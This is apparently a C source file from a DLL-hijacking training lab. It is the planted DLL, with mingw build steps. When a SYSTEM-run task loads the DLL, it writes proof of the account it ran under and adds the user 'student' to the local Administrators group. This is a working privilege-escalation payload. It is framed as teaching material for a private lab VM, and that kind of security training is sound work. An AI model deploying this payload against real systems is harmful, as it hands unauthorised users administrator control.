/*
 * hijack.c  -  the MALICIOUS DLL the learner plants for the DLL-hijack exercise.
 *
 * INERT MARKER PAYLOAD. On load (DllMain / DLL_PROCESS_ATTACH) it:
 *   1. writes a proof file recording the context it ran in, and
 *   2. adds the lab user 'student' to the local Administrators group.
 * It does NOT contain malware, network callbacks, or persistence beyond the group add
 * (which teardown.ps1 / the snapshot revert undoes). Use ONLY on your own lab VM.
 *
 * Build on Kali (match the victim architecture, 64-bit here):
 *     x86_64-w64-mingw32-gcc -shared -o hijackme.dll hijack.c
 * then copy hijackme.dll into C:\ReportTool on the victim. When the SYSTEM-run
 * reporter.exe loads it (via the ReportGen task), the payload runs as SYSTEM.
 */
#include <windows.h>

void run_payload(void) {
    /* Inert proof: record the account this DLL executed under. */
    system("cmd.exe /c echo DLL-HIJACK ran as %USERNAME% on %COMPUTERNAME% "
           "> C:\\Users\\Public\\proof_dll.txt 2>&1");
    system("cmd.exe /c whoami >> C:\\Users\\Public\\proof_dll.txt 2>&1");
    /* Lab escalation proof: add the foothold user to local Administrators. */
    system("cmd.exe /c net localgroup administrators student /add");
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    switch (reason) {
        case DLL_PROCESS_ATTACH:
            run_payload();
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}
